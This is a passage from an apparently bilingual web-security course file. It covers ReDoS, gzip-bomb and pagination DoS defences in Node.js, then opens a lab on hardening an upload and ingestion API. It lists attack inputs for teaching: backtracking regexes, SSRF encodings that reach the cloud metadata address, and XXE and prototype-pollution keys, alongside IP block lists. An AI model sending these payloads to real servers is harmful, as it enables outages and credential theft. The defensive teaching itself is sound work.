  <li><strong>Gửi ảnh Base64 trong JSON:</strong> vd tăng <code>express.json({ limit: '50mb' })</code> toàn cục chỉ vì một tuyến tải ảnh đại diện hoặc ảnh phòng lab → hạ trần JSON toàn cục về <code>64kb</code> và chuyển tải ảnh sang multipart hoặc URL ký sẵn R2/S3 (<a href="/courses/web-security/learn?lessonSlug=sec-6-2-upload">Bài 6.2</a>).</li>
</ul>
<p><strong>Checklist "grep codebase của bạn" trong 30 giây:</strong> chạy lệnh dưới đây trong thư mục dự án và soi từng dòng khớp kết quả:</p>
</div>
<pre><code class="language-bash"><span class="tok-comment"># Chạy trong repo dự án của bạn (vd LabFlow / SWP391) để tìm nhanh các điểm nóng DoS</span>
grep -rn "new RegExp&#92;|express.json(&#92;|take: Number(req.query" src/</code></pre>

<p>Đối chiếu những cách làm "tưởng đủ mà chưa đủ" với cách vá chuẩn production:</p>
<table>
  <thead>
    <tr>
      <th>Cách làm CHƯA ĐỦ (nhiều người tưởng đủ)</th>
      <th>Vì sao vẫn thủng</th>
      <th>Cách làm ĐÚNG chuẩn production</th>
    </tr>
  </thead>
  <tbody>
    <tr>
      <td>Bọc regex bằng <code>setTimeout</code> / <code>Promise.race</code></td>
      <td>Regex chạy đồng bộ trên Event Loop; timer không thể chạy cho tới khi regex quay lui xong</td>
      <td>Chặn độ dài chuỗi trước + viết regex tuyến tính hoặc dùng RE2 (hoặc cô lập regex người dùng nhập trong Worker thread có thể <code>terminate()</code>)</td>
    </tr>
    <tr>
      <td>Chỉ kiểm tra <code>req.headers['content-length']</code></td>
      <td>Bị vượt qua bằng <code>Transfer-Encoding: chunked</code> (không gửi header) hoặc bom <code>Content-Encoding: gzip</code></td>
      <td>Đếm byte thật trên luồng (<code>destroy()</code> sớm + HTTP <code>413</code>) VÀ đặt trần byte sau giải nén (hoặc đặt <code>inflate: false</code>)</td>
    </tr>
    <tr>
      <td>Tăng <code>express.json({ limit: '50mb' })</code> toàn cục</td>
      <td>Mở toang mọi API cho tấn công làm nổ RAM (OOM) dễ dàng</td>
      <td>Giữ mặc định toàn cục <code>64kb</code>–<code>100kb</code>; chỉ gắn giới hạn riêng cho đúng 1 route cần, còn file lớn dùng presigned URL</td>
    </tr>
    <tr>
      <td>Gọi <code>zlib.gunzipSync(buf)</code> xong mới kiểm <code>out.length</code></td>
      <td>RAM đã bị cấp phát hết (và server có thể đã chết OOM) trước khi dòng kiểm <code>out.length</code> kịp chạy</td>
      <td>Giải nén theo luồng qua <code>zlib.createGunzip()</code> và <code>destroy()</code> ngay khoảnh khắc tổng byte giải nén vượt trần</td>
    </tr>
    <tr>
      <td>Chỉ xoá lượng từ lồng nhau <code>(a+)+</code></td>
      <td>Regex bậc hai <code>O(n^2)</code> (như <code>^.*.*=$</code>) vẫn treo CPU nhiều giây nếu chuỗi đầu vào dài</td>
      <td>Ép trần <code>maxLength</code> trên mọi trường chuỗi TRƯỚC regex VÀ tránh các cụm đại diện mơ hồ đứng kề nhau</td>
    </tr>
    <tr>
      <td>Tin trực tiếp <code>take: Number(req.query.limit) || 20</code></td>
      <td><code>?limit=999999</code> kéo toàn bộ bảng vào RAM và đóng băng bước xuất JSON</td>
      <td>Ép trần <code>limit</code> ở server (<code>Math.min(Math.max(1, limit), 100)</code>) và chặn độ dài mảng đầu vào</td>
    </tr>
    <tr>
      <td>Chỉ đặt giới hạn ở Express mà quên Nginx</td>
      <td>Slowloris và body khổng lồ vẫn chiếm hết socket Node.js trước khi Express kịp từ chối</td>
      <td>Đặt giới hạn ở CẢ Nginx (<code>client_max_body_size</code>, timeout) lẫn máy chủ ứng dụng</td>
    </tr>
    <tr>
      <td>Chỉ trông cậy vào rate limit theo IP</td>
      <td>Chỉ 5 request từ 1 IP đã đủ treo CPU hàng phút bằng ReDoS hoặc nổ RAM bằng body 50 MB</td>
      <td>Sửa tận gốc độ phức tạp thuật toán/regex và ép giới hạn kích thước trước; xếp chồng rate limit ở ngoài</td>
    </tr>
  </tbody>
</table>

<h3>9. Phỏng vấn viên sẽ hỏi</h3>
<ol>
  <li><strong>"Giải thích ReDoS trong Node.js — vì sao chỉ 1 request dài 30 byte lại đánh sập được cả API, và dùng <code>Promise.race</code> kèm timeout có sửa được không?"</strong><br>
  <em>Gợi ý trả lời:</em> Bộ máy regex của V8 dùng NFA quay lui. Các mẫu có lượng từ lồng nhau như <code>([a-zA-Z0-9]+)+$</code> hoặc nhánh trùng lặp tốn thời gian hàm mũ <code>O(2^n)</code> khi gặp chuỗi không khớp ở ký tự cuối. Vì Node.js chạy JavaScript đồng bộ trên một luồng Event Loop duy nhất, một regex đó ghim CPU lên 100% và đóng băng request của mọi người dùng khác. <code>Promise.race</code> + <code>setTimeout</code> <strong>không</strong> sửa được vì callback của timer không thể chạy khi regex đồng bộ chưa kết thúc. Cách sửa đúng: chặn độ dài chuỗi trước, viết lại regex tuyến tính hoặc dùng engine tuyến tính RE2.</li>
  <li><strong>"Làm sao một request HTTP chỉ nặng 5 KB lại có thể ngốn tới 5 MB hoặc hơn RAM máy chủ dù Nginx đã đặt <code>client_max_body_size 1m</code>?"</strong><br>
  <em>Gợi ý trả lời:</em> Nhờ <strong>bom giải nén gzip (CWE-409)</strong> qua header <code>Content-Encoding: gzip</code>. Ký tự lặp nén được hơn 1.000 lần nên gói 5 KB lọt qua trần 1 MB của Nginx rồi bung phồng trong RAM nếu middleware tự giải nén không có trần. Phòng thủ: tắt giải nén request body (<code>express.json({ inflate: false })</code>) nếu không dùng, hoặc giải nén dạng luồng có đếm tổng byte sau giải nén và huỷ luồng ngay khi vượt ngưỡng (HTTP <code>413</code>).</li>
  <li><strong>"API của bạn có <code>GET /orders?limit=20</code>. Điều gì xảy ra nếu ai đó gửi <code>?limit=1000000</code>, và API còn cần giới hạn kích thước ẩn nào nữa?"</strong><br>
  <em>Gợi ý trả lời:</em> Đó là lỗ hổng <strong>OWASP API4:2023 Unrestricted Resource Consumption</strong>: không ép trần <code>limit</code> khiến DB và backend phải nạp và serialize cả bảng vào RAM. Cần ép trần phân trang ở server (vd <code>1..100</code>), chặn độ dài mảng đầu vào, chặn độ sâu JSON lồng nhau (tránh tràn stack đệ quy), đặt <code>headersTimeout</code>/<code>requestTimeout</code> chống Slowloris và đặt <code>statement_timeout</code> cho DB.</li>
  <li><strong>"Chuyển từ Node.js sang Spring Boot (Java) thì có hết ReDoS không?"</strong><br>
  <em>Gợi ý trả lời:</em> Không! <code>java.util.regex.Pattern</code> của Java cũng là bộ máy NFA quay lui. Thay vì đóng băng 1 luồng Event Loop, kẻ xấu chỉ cần gửi vài trăm request ReDoS nhỏ xíu là chiếm hết pool luồng của Tomcat (mặc định 200 luồng) khiến toàn bộ ứng dụng Spring Boot tê liệt. Ở Java vẫn phải dùng regex tuyến tính, possessive quantifier (<code>++</code>), giới hạn độ dài (<code>@Size</code>), hoặc thư viện <code>re2j</code> tuyến tính — cùng các giới hạn Tomcat và <code>spring.data.web.pageable.max-page-size</code>.</li>
</ol>

<h3>🧪 Thực hành (15–20 phút)</h3>
<div class="callout ok">
<ol>
  <li><strong>Chạy đủ 4 chương trình demo trên máy bạn</strong> từ thư mục gốc để tự mắt quan sát Event Loop Lag, bom gzip khuếch đại 1.022 lần, chặn tràn stack và chênh lệch <code>O(n^2)</code> vs <code>O(n)</code>:
    <code>node chay/sec-6-4-redos/01-redos-dong-bang-event-loop.mjs</code>,
    <code>node chay/sec-6-4-redos/02-payload-va-bom-giai-nen.mjs</code>,
    <code>node chay/sec-6-4-redos/03-gioi-han-phan-trang-va-o-n2.mjs</code> và
    <code>node --test chay/sec-6-4-redos/04-test-hoi-quy-dos.mjs</code>.</li>
  <li><strong>Hoàn thiện hàm <code>validateTagListSafe(tags)</code></strong> trong tệp <code>chay/sec-6-4-redos/03-gioi-han-phan-trang-va-o-n2.mjs</code> ngay tại dấu <code>// TODO (Bai tap Thuc hanh)</code> với đủ 4 chốt chặn: (a) <code>tags</code> là Array có độ dài <code>&lt;= 20</code> (vượt quá thì ném <code>Error('ERR_TOO_MANY_TAGS')</code>); (b) mỗi phần tử là string dài <code>1..32</code> ký tự được kiểm <em>trước</em> khi gọi regex; (c) khớp regex tuyến tính <code>/^[a-z0-9-]+$/</code>; (d) lọc trùng trong <code>O(n)</code> bằng <code>Set</code> rồi trả về mảng tag duy nhất.</li>
  <li><strong>Thêm Test #9</strong> vào <code>chay/sec-6-4-redos/04-test-hoi-quy-dos.mjs</code>, import <code>validateTagListSafe</code> và kiểm chứng: mảng 21 phần tử ném <code>ERR_TOO_MANY_TAGS</code>, một tag dài 5.000 ký tự bị từ chối trong <code>&lt; 5 ms</code>, và <code>['node-js', 'security', 'node-js']</code> trả về <code>['node-js', 'security']</code>.</li>
  <li><strong>Bật lab HTTP cục bộ</strong> <code>node chay/sec-6-4-redos/05-lab-http-cuc-bo.mjs</code> (chỉ chạy ở <code>127.0.0.1:18564</code>) và chạy thử cả 3 lệnh <code>curl</code> ở Mục 5A, xong nhấn <code>Ctrl+C</code> để tắt sạch máy chủ.</li>
</ol>
<p><strong>Đạt khi:</strong> lệnh <code>node --test chay/sec-6-4-redos/04-test-hoi-quy-dos.mjs</code> in ra <code>tests 9</code>, <code>pass 9</code>, <code>fail 0</code>, và lệnh <code>curl</code> gửi body 100 KB tới <code>/safe/check-username</code> nhận về đúng HTTP <code>413 Payload Too Large</code>.</p>
</div>

<h3>🗂 Thuật ngữ trong bài</h3>
<div class="kv-grid">
  <div class="kv"><span class="k">ReDoS (Từ chối dịch vụ bằng Regex)</span><span class="v">Tình trạng cạn kiệt CPU do regex quay lui chạy mất thời gian hàm mũ hoặc bậc hai trên chuỗi không khớp được chế tạo cố ý (CWE-1333).</span></div>
  <div class="kv"><span class="k">Catastrophic Backtracking (Quay lui bùng nổ)</span><span class="v">Hiện tượng bộ máy regex NFA thử số tổ hợp tăng theo cấp số nhân khi gặp lượng từ lồng nhau hoặc nhánh trùng lặp bị sai ở cuối chuỗi.</span></div>
  <div class="kv"><span class="k">Event Loop Lag (Độ trễ vòng lặp sự kiện)</span><span class="v">Khoảng chênh lệch giữa lúc timer/callback Node.js đáng lẽ phải chạy và lúc nó thực sự chạy — vọt cao khi tác vụ CPU đồng bộ chặn luồng.</span></div>
  <div class="kv"><span class="k">Asymmetric DoS (DoS bất đối xứng)</span><span class="v">Kiểu tấn công tầng ứng dụng mà kẻ xấu chỉ tốn chi phí cực nhỏ (1 request 30 byte) nhưng ép máy chủ đốt lượng CPU hoặc RAM khổng lồ.</span></div>
  <div class="kv"><span class="k">Decompression Bomb (Bom giải nén)</span><span class="v">Gói nén kích thước rất nhỏ nhưng khi giải nén bung phồng gấp hàng trăm tới hàng nghìn lần để làm cạn RAM hoặc ổ đĩa máy chủ (CWE-409).</span></div>
  <div class="kv"><span class="k">RE2 (Bộ máy regex tuyến tính)</span><span class="v">Bộ máy regex dựa trên DFA đảm bảo thời gian chạy tuyến tính O(n), miễn nhiễm hoàn toàn với quay lui bùng nổ.</span></div>
  <div class="kv"><span class="k">Slowloris (Tấn công nhỏ giọt)</span><span class="v">Kỹ thuật mở nhiều kết nối HTTP rồi gửi header thật chậm để giữ kín khe kết nối cho tới khi người dùng thật không truy cập được.</span></div>
  <div class="kv"><span class="k">HTTP 413 Payload Too Large</span><span class="v">Mã trạng thái chuẩn trả về khi máy chủ cắt sớm request có phần thân thô hoặc sau giải nén vượt trần byte cho phép.</span></div>
</div>

<h3>📌 Tóm tắt</h3>
<ul>
  <li>DoS tầng ứng dụng ngay trong code của bạn không cần botnet: chỉ một chuỗi ReDoS 30 byte, một bom gzip 5 KB, một JSON 72 KB lồng sâu hay <code>?limit=999999</code> từ một laptop đã đủ đóng băng hoặc làm nổ RAM máy chủ.</li>
  <li>Node.js chạy JavaScript trên một luồng Event Loop duy nhất, nên regex quay lui đồng bộ đóng băng <em>mọi</em> người dùng cùng lúc — và <code>setTimeout</code> / <code>Promise.race</code> không thể cắt ngang một regex đồng bộ đang chạy.</li>
  <li>Triệt tiêu ReDoS bằng hai luật thép: luôn kiểm độ dài chuỗi <strong>trước</strong> khi chạy regex, và chỉ viết regex tuyến tính (không lượng từ lồng nhau hay cụm đại diện kề nhau) hoặc dùng engine tuyến tính như RE2.</li>
  <li>Không bao giờ chỉ tin <code>Content-Length</code>: phải đếm byte thật trên luồng đến, ngắt sớm trả HTTP <code>413</code>, đặt trần byte sau giải nén <code>gzip</code> (hoặc đặt <code>inflate: false</code>), và kiểm độ sâu JSON bằng vòng lặp.</li>
  <li>Ép trần <code>limit</code> phân trang và độ dài mọi mảng đầu vào ở server (OWASP <code>API4:2023</code>), thay tra cứu mảng lồng nhau <code>O(n^2)</code> bằng <code>Set</code>/<code>Map</code>, và cấu hình timeout ở cả Nginx lẫn Node.js / Spring Boot Tomcat.</li>
  <li>Giữ giới hạn JSON toàn cục nhỏ (<code>64kb</code>–<code>100kb</code>) và khoá chặt mọi ngưỡng CPU/kích thước/độ sâu/phân trang bằng test hồi quy tự động để không lần refactor nào vô tình mở lại lỗ hổng DoS.</li>
</ul>

<a class="link-card" href="https://owasp.org/www-community/attacks/Regular_expression_Denial_of_Service_-_ReDoS" target="_blank" rel="noopener">
  <span class="lc-ico">📜</span>
  <span class="lc-body"><span class="lc-title">OWASP — Regular expression Denial of Service (ReDoS)</span><span class="lc-sub">Tài liệu chính thức của OWASP giải thích các mẫu Evil Regex, cơ chế quay lui NFA và ví dụ lỗ hổng thực tế.</span></span>
</a>
<a class="link-card" href="https://cheatsheetseries.owasp.org/cheatsheets/Denial_of_Service_Cheat_Sheet.html" target="_blank" rel="noopener">
  <span class="lc-ico">🛡️</span>
  <span class="lc-body"><span class="lc-title">OWASP Denial of Service Cheat Sheet</span><span class="lc-sub">Bảng kiểm thực chiến về phòng chống ReDoS, giới hạn kích thước payload, bom giải nén, timeout và thiết kế chống cạn tài nguyên.</span></span>
</a>
<a class="link-card" href="https://cwe.mitre.org/data/definitions/1333.html" target="_blank" rel="noopener">
  <span class="lc-ico">📚</span>
  <span class="lc-body"><span class="lc-title">MITRE CWE-1333 — Inefficient Regular Expression Complexity</span><span class="lc-sub">Đặc tả chuẩn về lỗ hổng ReDoS, bao gồm cả độ phức tạp hàm mũ lẫn bậc hai và hướng dẫn khắc phục.</span></span>
</a>
<a class="link-card" href="https://cwe.mitre.org/data/definitions/400.html" target="_blank" rel="noopener">
  <span class="lc-ico">📚</span>
  <span class="lc-body"><span class="lc-title">MITRE CWE-400 — Uncontrolled Resource Consumption</span><span class="lc-sub">Nhóm điểm yếu gốc bao trùm cạn kiệt bộ nhớ, bom giải nén, đệ quy không giới hạn và thiếu hạn mức tài nguyên.</span></span>
</a>
<a class="link-card" href="https://owasp.org/API-Security/" target="_blank" rel="noopener">
  <span class="lc-ico">🔐</span>
  <span class="lc-body"><span class="lc-title">OWASP API Security Top 10 (API4:2023 Unrestricted Resource Consumption)</span><span class="lc-sub">Tài liệu chuẩn về các giới hạn tài nguyên cho API: trần phân trang, giới hạn mảng hàng loạt, trần body và timeout.</span></span>
</a>
<a class="link-card" href="https://nodejs.org/api/http.html" target="_blank" rel="noopener">
  <span class="lc-ico">⚙️</span>
  <span class="lc-body"><span class="lc-title">Tài liệu chính thức Node.js — node:http Server Timeouts</span><span class="lc-sub">Tài liệu gốc về headersTimeout, requestTimeout, keepAliveTimeout và maxHeadersCount để chống Slowloris.</span></span>
</a>
<a class="link-card" href="/courses/ddos-protection">
  <span class="lc-ico">🧭</span>
  <span class="lc-body"><span class="lc-title">Khoá học: DDoS Protection &amp; Traffic Defense</span><span class="lc-sub">Học nửa còn lại của phòng thủ DoS: chống DDoS lưu lượng tầng mạng, WAF, rate limiting và lọc lưu lượng ở biên.</span></span>
</a>
<a class="link-card" href="/courses/nginx">
  <span class="lc-ico">🧭</span>
  <span class="lc-body"><span class="lc-title">Khoá học: Nginx</span><span class="lc-sub">Làm chủ client_max_body_size, các chỉ thị timeout, bộ đệm reverse proxy và rate limiting ngay ngoài cổng VPS.</span></span>
</a>
</div>
`,
    },
    {
      title: "6.5 — 🧪 Lab 6: SSRF, File Uploads, Parsing & DoS + 🛠 Milestone 6|||6.5 — 🧪 Lab 6: SSRF, Tải file, Parsing & DoS + 🛠 Mốc dự án 6",
      slug: "sec-6-5-lab",
      type: "EXERCISE",
      isFreePreview: true,
      description: "Thực hành tổng hợp phá, vá và chấm điểm tự động 10/10 cho 4 trụ cột Chương 6 (SSRF danh sách trắng + ghim IP, tải file theo magic bytes + sở hữu key R2/S3, chặn XXE/Prototype Pollution/HMAC, chống ReDoS/bom giải nén/phân trang không trần) và hoàn thành Mốc dự án 6.",
      content: `
<div class="ml-en">
<span class="eyebrow">Chapter 6 · Lesson 6.5 · Lab &amp; Project Milestone 6</span>
<h2>Break, patch, and score a server-side ingestion API hit by 10 Chapter 6 vulnerabilities — then harden your course project</h2>
<p class="lead">Across Lessons 6.1 to 6.4, you saw how attackers turn your own server against itself: making it fetch cloud metadata via SSRF, accepting disguised executable uploads, weaponising XML/YAML/JSON parsers, and freezing the Event Loop with a single tiny payload. In this hands-on Chapter 6 capstone lab, you combine all four pillars into one realistic engineering ticket: reproduce 10 server-side ingestion bugs in LabFlow, fix every single one cleanly without breaking legitimate requests, score 10/10 on the automated test grader, and deliver Project Milestone 6 for your course topic.</p>

<h3>Context &amp; real work ticket: hardening the LabFlow Import &amp; Media Gateway before launch</h3>
<p>Picture your second backend sprint on <strong>LabFlow</strong> — the university lab and equipment booking portal. To let lecturers import course lab posters, collect student PDF/PNG lab reports, upload XML equipment schedules, save dashboard preferences, and search room tags, the team just shipped a new <strong>Import &amp; Media Gateway</strong> service. Before go-live, the security review opens a release-blocking ticket: the gateway carries <strong>10 server-side ingestion vulnerabilities</strong> spanning SSRF, file uploads, dangerous parsing, and self-inflicted Denial of Service (DoS).</p>

<p>Think of these four defence pillars as <strong>four checkpoints at a university logistics warehouse</strong>. Checkpoint 1 (<strong>SSRF defence</strong>) stops the front-desk runner from carrying a stranger&apos;s errand note straight into the private server vault (<code>169.254.169.254</code> or <code>127.0.0.1</code>) — even when the address is written in decimal digits or hidden behind a <code>302</code> redirect. Checkpoint 2 (<strong>Safe file uploads</strong>) runs every incoming parcel through an X-ray scanner (magic bytes and pixel dimensions) instead of trusting the sticker on the box, strips malicious paths into server-generated UUID locker keys, verifies parcel ownership at pickup, and shreds oversized parcels immediately. Checkpoint 3 (<strong>Safe parsing</strong>) rejects any XML form carrying hidden macro instructions (<code>DOCTYPE</code>/<code>ENTITY</code>), guards the shared master blueprint (<code>Object.prototype</code>) against key tampering, and checks cryptographic HMAC seals before trusting state data. Checkpoint 4 (<strong>Self-inflicted DoS limits</strong>) ensures no single guest can lock the lone cashier inside a backtracking regex maze, detonate a compressed foam bomb in memory, nest JSON 200 levels deep, or request 999,999 records in one call.</p>

<div class="callout warn">
  <p><strong>Ethics &amp; safety rule:</strong> Every attack demonstration in this lab runs strictly inside your local Node.js process or against your own loopback server on <code>127.0.0.1</code>. Never send SSRF probes, malicious uploads, XXE payloads, prototype pollution payloads, ReDoS strings, or gzip bombs to any website, API, or cloud host you do not own or have written permission to test.</p>
</div>

<p><img src="https://media.cuongthai.com/images/courses/web-security/sec-6-5-lab-a1.webp" alt="Illustration of the four-pillar Chapter 6 Server-Side Ingestion Gateway: an outbound SSRF allowlist and IP-pinning gate blocking boomerang arrows toward internal metadata, an X-ray file-upload scanner checking real binary signatures before isolated object storage, a safe parser blocking external entities and prototype blueprint tampering, and a resource pressure valve stopping backtracking mazes and decompression bombs."></p>
<p>The illustration above maps how all four checkpoints interlock: outbound requests pass through a strict allowlist with IP pinning, uploaded bytes are X-rayed and isolated in object storage with ownership checks, parsers refuse external entities and prototype keys, and strict CPU/RAM/query caps protect availability.</p>

<div class="lz-map">
  <div class="lz-node">
    <span class="lz-badge">1</span>
    <div class="lz-nbody">
      <div class="lz-ntitle">Pillar 1 · SSRF Defence (Lesson 6.1 · Tests #1–#2)</div>
      <div class="lz-nsub">Enforce <code>https:</code> only, exact host allowlist, block all private/loopback/link-local/CGNAT/ULA/NAT64 IPv4 &amp; IPv6 ranges plus IP encodings (<code>2852039166</code>, <code>127.1</code>, <code>[::ffff:169.254.169.254]</code>), refuse <code>3xx</code> redirects, inspect all DNS records, and pin the validated IP against DNS rebinding.</div>
    </div>
  </div>
  <div class="lz-node">
    <span class="lz-badge">2</span>
    <div class="lz-nbody">
      <div class="lz-ntitle">Pillar 2 · Safe File Uploads (Lesson 6.2 · Tests #3–#5)</div>
      <div class="lz-nsub">Verify real magic bytes (PNG/JPEG/PDF), block disguised SVG/HTML/ZIP, replace client filenames (<code>../../</code>, Unicode RTL) with server UUID keys, guard PNG IHDR pixel dimensions against pixel floods, downgrade active presign types via <code>safePresignContentType</code>, enforce key ownership (<code>403 KEY_NOT_OWNED</code>), and delete oversized objects immediately.</div>
    </div>
  </div>
  <div class="lz-node">
    <span class="lz-badge">3</span>
    <div class="lz-nbody">
      <div class="lz-ntitle">Pillar 3 · Safe Parsing: XXE, Prototype Pollution &amp; HMAC (Lesson 6.3 · Tests #6–#7)</div>
      <div class="lz-nsub">Reject <code>&lt;!DOCTYPE</code> and <code>&lt;!ENTITY</code> upfront (stopping XXE and Billion Laughs), block <code>__proto__</code>, <code>constructor</code>, and <code>prototype</code> at every depth in <code>safeDeepMerge</code> with <code>Object.create(null)</code>, and verify HMAC-SHA256 via <code>crypto.timingSafeEqual</code> before deserialising signed state.</div>
    </div>
  </div>
  <div class="lz-node">
    <span class="lz-badge">4</span>
    <div class="lz-nbody">
      <div class="lz-ntitle">Pillar 4 · Self-Inflicted DoS Limits (Lesson 6.4 · Tests #8–#10)</div>
      <div class="lz-nsub">Replace catastrophic backtracking regex with a linear-time pattern + length cap, stream-bound <code>gunzip</code> decompression early (<code>413</code>), scan JSON depth iteratively before <code>JSON.parse</code> (shielding downstream recursive handlers from stack-overflow <code>RangeError</code> and excessive RAM usage), clamp pagination to <code>[1..50]</code>, cap filter arrays, and use <code>Set</code> (<code>O(n+m)</code>) instead of nested <code>Array.includes</code>.</div>
    </div>
  </div>
</div>

<h3>Lab requirements (in order)</h3>
<p>All lab files live in <code>chay/sec-6-5-lab/</code> and run on plain Node.js 22+ with zero npm installs. Create <code>chay/sec-6-5-lab/my-fix.mjs</code> exporting the 12 functions checked by the automated grader (<code>isBlockedIp</code>, <code>safeFetchPreview</code>, <code>detectRealFileType</code>, <code>safePresignContentType</code>, <code>createHardenedStorage</code>, <code>parseScheduleXmlSafe</code>, <code>safeDeepMerge</code>, <code>signStatePayload</code>, <code>verifySignedState</code>, <code>validateTagSafe</code>, <code>ingestJsonPayloadSafe</code>, <code>listRoomsSafe</code>), and satisfy all 10 numbered requirements below:</p>

<ol>
  <li><strong>SSRF scheme, allowlist &amp; full IP range blocking (Test #1):</strong> Allow only <code>https:</code> on default port <code>443</code> with no embedded credentials; reject direct IP hosts (including decimal <code>2852039166</code>, shorthand <code>127.1</code>, and IPv4-mapped IPv6 <code>[::ffff:169.254.169.254]</code>) with <code>403</code>; permit only exact hostnames in <code>new Set([&apos;docs.labflow.vn&apos;, &apos;cdn.partner-edu.example&apos;])</code>; and ensure <code>isBlockedIp()</code> blocks loopback, RFC 1918 private, CGNAT (<code>100.64.0.0/10</code>), link-local/IMDS (<code>169.254.0.0/16</code>), IPv6 <code>::1</code>, ULA (<code>fc00::/7</code>), link-local (<code>fe80::/10</code>), IPv4-mapped <code>::ffff:0:0/96</code>, and NAT64 <code>64:ff9b::/96</code> (see the quick glossary right below).</li>
  <li><strong>SSRF redirect refusal, full DNS check &amp; IP pinning (Test #2):</strong> Call <code>resolveAllDns(hostname)</code> once, reject with <code>403 SSRF_BLOCKED_RESOLVED_IP</code> if <em>any</em> returned IP is blocked, pass the validated <code>pinnedIp</code> and <code>redirect: &apos;manual&apos;</code> straight to <code>transport</code> (so DNS rebinding cannot flip to <code>127.0.0.1</code> on a second lookup), and reject any <code>3xx</code> response with <code>403 SSRF_REDIRECT_FORBIDDEN</code>.</li>
  <li><strong>Real magic bytes &amp; UUID storage keys (Test #3):</strong> Inspect leading binary bytes in <code>detectRealFileType(buf)</code> to recognise genuine PNG (<code>89 50 4E 47 0D 0A 1A 0A</code>), JPEG (<code>FF D8 FF</code>), and PDF (<code>%PDF-</code>); explicitly detect ZIP/DOCX/JAR (<code>50 4B 03 04</code>) and reject with <code>415 ARCHIVE_NOT_ALLOWED</code>; reject disguised SVG/HTML with <code>415</code>; discard client filenames completely (neutralising <code>../../</code> and Unicode RTL <code>&#92;u202E</code>) in favour of <code>uploads/&lt;userId&gt;/&lt;uuid&gt;.&lt;ext&gt;</code>.</li>
  <li><strong>PNG pixel flood guard, real byte size &amp; safe download/presign headers (Test #4):</strong> Ignore client-declared size and enforce <code>MAX_UPLOAD_BYTES</code> (2 MB) against actual <code>buffer.length</code>; parse PNG <code>IHDR</code> width &times; height and block images exceeding <code>25,000,000</code> pixels with <code>413 PIXEL_FLOOD_BLOCKED</code>; return <code>X-Content-Type-Options: nosniff</code> and <code>Content-Disposition: attachment</code>; and make <code>safePresignContentType()</code> downgrade HTML, SVG, JS, and XML (by MIME or file extension) to <code>application/octet-stream</code>.</li>
  <li><strong>Presign <code>/complete</code> ownership &amp; orphan deletion (Test #5):</strong> Verify the submitted object key starts with <code>uploads/&lt;callerId&gt;/</code> and contains no <code>..</code> (otherwise return <code>403 KEY_NOT_OWNED</code>); when the uploaded object exceeds <code>MAX_UPLOAD_BYTES</code>, delete it from storage immediately and return <code>413 UPLOAD_TOO_LARGE_DELETED</code> with <code>deletedOrphan: true</code>.</li>
  <li><strong>XXE &amp; XML Bomb defence (Test #6):</strong> In <code>parseScheduleXmlSafe(xmlText)</code>, enforce a 32 KB ceiling and reject any <code>&lt;!DOCTYPE</code> or <code>&lt;!ENTITY</code> declaration with <code>400 ERR_XML_DTD_FORBIDDEN</code> before extracting <code>&lt;room&gt;</code>; return <code>200</code> with the clean room code for valid entity-free XML.</li>
  <li><strong>Prototype Pollution &amp; HMAC-signed state defence (Test #7):</strong> In <code>safeDeepMerge(target, source)</code>, reject <code>__proto__</code>, <code>constructor</code>, and <code>prototype</code> at every recursion level by throwing <code>ERR_PROTOTYPE_POLLUTION_BLOCKED</code>, store nested maps via <code>Object.create(null)</code>, and cap recursion depth; in <code>verifySignedState(token, secret)</code>, validate the HMAC-SHA256 signature with <code>crypto.timingSafeEqual</code> (checking byte length first) before calling <code>JSON.parse</code>.</li>
  <li><strong>ReDoS defence (Test #8):</strong> In <code>validateTagSafe(rawTag)</code>, reject empty strings or inputs longer than <code>64</code> characters before touching regex, and replace the nested quantifier <code>^([a-zA-Z0-9]+)+&#36;</code> with a linear-time pattern <code>^[a-zA-Z0-9]+(?:-[a-zA-Z0-9]+)*&#36;</code> so adversarial input (<code>&apos;a&apos;.repeat(35) + &apos;!&apos;</code>) finishes in under 5 ms.</li>
  <li><strong>Gzip decompression bomb &amp; deep JSON nesting guard (Test #9):</strong> In <code>ingestJsonPayloadSafe()</code>, stream gzip input through <code>zlib.createGunzip()</code> and abort with <code>413 ERR_DECOMPRESSED_TOO_LARGE</code> as soon as expanded bytes pass <code>16 KB</code>; before <code>JSON.parse</code>, scan nesting depth iteratively (non-recursively, skipping brackets inside quoted strings) and reject payloads deeper than <code>16</code> levels with <code>400 ERR_JSON_TOO_DEEP</code> (stopping deeply nested objects before they waste RAM or overflow the call stack with <code>RangeError</code> in downstream recursive handlers such as deep-merge or validators — V8&apos;s own <code>JSON.parse</code> has been iterative since V8 7.6).</li>
  <li><strong>Bounded pagination &amp; <code>O(n+m)</code> filtering (Test #10):</strong> In <code>listRoomsSafe(rooms, opts)</code>, reject filter arrays larger than <code>20</code> tags (<code>400 TOO_MANY_FILTER_TAGS</code>), clamp <code>limit</code> strictly into <code>[1..50]</code> (default <code>20</code>), and convert <code>wantedTags</code> into a <code>Set</code> so membership lookups stay <code>O(1)</code> per tag instead of nested <code>Array.includes</code>.</li>
</ol>

<div class="callout ok">
  <p><strong>Quick glossary for Requirement 1 (CIDR &amp; blocked IP ranges):</strong></p>
  <ul>
    <li><strong>CIDR notation (e.g. <code>/10</code>, <code>/16</code>):</strong> The number after the slash tells you how many leading bits of an IP address must match. For example, <code>100.64.0.0/10</code> matches every IPv4 address sharing the same first 10 bits (<code>100.64.0.0</code> through <code>100.127.255.255</code>).</li>
    <li><strong>CGNAT (<code>100.64.0.0/10</code>, RFC 6598):</strong> Carrier-Grade NAT internal range used by ISPs, cloud VPCs, and private VPN/container meshes (such as Tailscale) — never a public internet destination your server should fetch.</li>
    <li><strong>Link-local (<code>169.254.0.0/16</code>, <code>fe80::/10</code>) &amp; IMDS (<code>169.254.169.254</code>):</strong> Link-local addresses only work on the machine&apos;s direct network segment. On AWS, GCP, and Azure, <code>169.254.169.254</code> hosts the <strong>Instance Metadata Service (IMDS)</strong>, where cloud VMs fetch temporary IAM credentials and instance configuration.</li>
    <li><strong>ULA (<code>fc00::/7</code>):</strong> Unique Local Addresses — IPv6&apos;s equivalent of RFC 1918 private IPv4 ranges (<code>10.0.0.0/8</code>, <code>172.16.0.0/12</code>, <code>192.168.0.0/16</code>), reserved for internal networks and services.</li>
    <li><strong>IPv4-mapped IPv6 (<code>::ffff:0:0/96</code>) &amp; NAT64 (<code>64:ff9b::/96</code>):</strong> IPv6 formats and translation bridges that wrap an IPv4 address inside IPv6 (e.g. <code>::ffff:169.254.169.254</code> or <code>64:ff9b::a9fe:a9fe</code> both reach <code>169.254.169.254</code>), letting attackers slip past naive IPv4-only filters.</li>
  </ul>
</div>

<h3>Starter code — run and watch 10 Chapter 6 bugs break LabFlow</h3>
